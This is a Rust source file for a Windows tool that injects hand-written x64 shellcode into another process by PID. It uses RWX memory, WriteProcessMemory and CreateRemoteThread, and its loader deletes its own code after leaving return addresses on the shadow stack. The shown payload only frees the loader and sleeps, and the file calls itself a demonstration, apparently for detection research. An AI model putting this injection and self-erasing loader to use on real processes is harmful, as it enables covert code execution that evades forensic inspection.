//! Injects a self-deleting loader into a process that has a user shadow stack, for a harmless
//! demonstration. The loader makes nested calls (leaving return addresses into its own region on the
//! shadow stack), jumps to a tiny resident payload, and the payload frees the loader region. The
//! thread then idles in the resident payload, so the loader's code is gone but its return addresses
//! survive on the shadow stack. No real payload runs.
//!
//! usage: shadow-inject <pid>

use std::ffi::c_void;

type Handle = *mut c_void;

#[link(name = "kernel32")]
extern "system" {
    fn OpenProcess(access: u32, inherit: i32, pid: u32) -> Handle;
    fn GetModuleHandleA(name: *const u8) -> Handle;
    fn GetProcAddress(module: Handle, name: *const u8) -> usize;
    fn GetProcessMitigationPolicy(p: Handle, policy: i32, buf: *mut u32, len: usize) -> i32;
    fn VirtualAllocEx(p: Handle, addr: usize, size: usize, kind: u32, protect: u32) -> usize;
    fn WriteProcessMemory(p: Handle, addr: usize, src: *const u8, len: usize, written: *mut usize) -> i32;
    fn CreateRemoteThread(p: Handle, attrs: Handle, stack: usize, start: usize, param: usize, flags: u32, tid: *mut u32) -> Handle;
    fn CloseHandle(h: Handle) -> i32;
    fn GetLastError() -> u32;
}

const DEPTH: u8 = 0x1F;

// Loader: recurses DEPTH deep (return addresses land in this region), then jumps to the payload.
// rcx = param block on entry; rsi holds it across the recursion and into the payload.
#[rustfmt::skip]
const LOADER: [u8; 47] = [
    0x48, 0x83, 0xEC, 0x28,             // sub  rsp, 0x28
    0x48, 0x89, 0xCE,                   // mov  rsi, rcx            ; param
    0xB9, DEPTH, 0x00, 0x00, 0x00,      // mov  ecx, DEPTH
    0xE8, 0x0A, 0x00, 0x00, 0x00,       // call recurse
    0x48, 0x8B, 0x46, 0x18,             // mov  rax, [rsi+0x18]     ; payload entry
    0x48, 0x83, 0xC4, 0x28,             // add  rsp, 0x28
    0xFF, 0xE0,                         // jmp  rax
    // recurse:
    0x48, 0x83, 0xEC, 0x28,             // sub  rsp, 0x28
    0x85, 0xC9,                         // test ecx, ecx
    0x74, 0x07,                         // jz   done
    0xFF, 0xC9,                         // dec  ecx
    0xE8, 0xF1, 0xFF, 0xFF, 0xFF,       // call recurse
    0x48, 0x83, 0xC4, 0x28,             // done: add rsp, 0x28
    0xC3,                               // ret
];

// Payload (resident): frees the loader region, then sleeps forever. rsi = param block.
#[rustfmt::skip]
const PAYLOAD: [u8; 28] = [
    0x48, 0x83, 0xEC, 0x28,             // sub  rsp, 0x28
    0x48, 0x8B, 0x4E, 0x10,             // mov  rcx, [rsi+0x10]     ; loader base
    0x31, 0xD2,                         // xor  edx, edx
    0x41, 0xB8, 0x00, 0x80, 0x00, 0x00, // mov  r8d, 0x8000         ; MEM_RELEASE
    0xFF, 0x16,                         // call [rsi]               ; VirtualFree
    // loop:
    0xB9, 0xFF, 0xFF, 0xFF, 0x0F,       // mov  ecx, 0x0FFFFFFF
    0xFF, 0x56, 0x08,                   // call [rsi+8]             ; Sleep
    0xEB, 0xF6,                         // jmp  loop
];

fn proc_addr(name: &str) -> usize {
    let mut n = name.as_bytes().to_vec();
    n.push(0);
    unsafe { GetProcAddress(GetModuleHandleA(b"kernel32\0".as_ptr()), n.as_ptr()) }
}

fn write(p: Handle, addr: usize, bytes: &[u8]) -> bool {
    unsafe { WriteProcessMemory(p, addr, bytes.as_ptr(), bytes.len(), std::ptr::null_mut()) != 0 }
}

fn main() {
    let pid: u32 = std::env::args().nth(1).and_then(|a| a.parse().ok()).unwrap_or_else(|| {
        eprintln!("usage: shadow-inject <pid>");
        std::process::exit(1);
    });

    let virtual_free = proc_addr("VirtualFree");
    let sleep = proc_addr("Sleep");
    assert!(virtual_free != 0 && sleep != 0, "could not resolve kernel32 exports");

    let access = 0x0008 | 0x0010 | 0x0020 | 0x0400 | 0x0002; // VM_OP|VM_READ|VM_WRITE|QUERY|CREATE_THREAD
    let p = unsafe { OpenProcess(access, 0, pid) };
    if p.is_null() {
        eprintln!("cannot open pid {pid}, error {}", unsafe { GetLastError() });
        std::process::exit(2);
    }

    let mut policy = 0u32;
    unsafe { GetProcessMitigationPolicy(p, 15, &mut policy, 4) };
    if policy & 1 == 0 {
        eprintln!("pid {pid} has no user shadow stack, nothing to demonstrate there");
        std::process::exit(3);
    }

    const RWX: u32 = 0x40;
    const COMMIT_RESERVE: u32 = 0x3000;
    let resident = unsafe { VirtualAllocEx(p, 0, 0x1000, COMMIT_RESERVE, RWX) };
    let loader = unsafe { VirtualAllocEx(p, 0, 0x1000, COMMIT_RESERVE, RWX) };
    assert!(resident != 0 && loader != 0, "VirtualAllocEx failed: {}", unsafe { GetLastError() });

    // Param block at the start of the resident region, payload code right after it.
    let payload_entry = resident + 0x40;
    let mut param = [0u8; 0x40];
    param[0x00..0x08].copy_from_slice(&(virtual_free as u64).to_le_bytes());
    param[0x08..0x10].copy_from_slice(&(sleep as u64).to_le_bytes());
    param[0x10..0x18].copy_from_slice(&(loader as u64).to_le_bytes());
    param[0x18..0x20].copy_from_slice(&(payload_entry as u64).to_le_bytes());

    let ok = write(p, resident, &param)
        && write(p, payload_entry, &PAYLOAD)
        && write(p, loader, &LOADER);
    assert!(ok, "WriteProcessMemory failed: {}", unsafe { GetLastError() });

    let mut tid = 0u32;
    let t = unsafe { CreateRemoteThread(p, std::ptr::null_mut(), 0, loader, resident, 0, &mut tid) };
    if t.is_null() {
        eprintln!("CreateRemoteThread failed: {}", unsafe { GetLastError() });
        std::process::exit(4);
    }
    unsafe {
        CloseHandle(t);
        CloseHandle(p);
    }
    println!("injected into pid {pid}, thread {tid}");
    println!("loader region (will vanish): {loader:#x}");
    println!("resident payload region:     {resident:#x}");
}
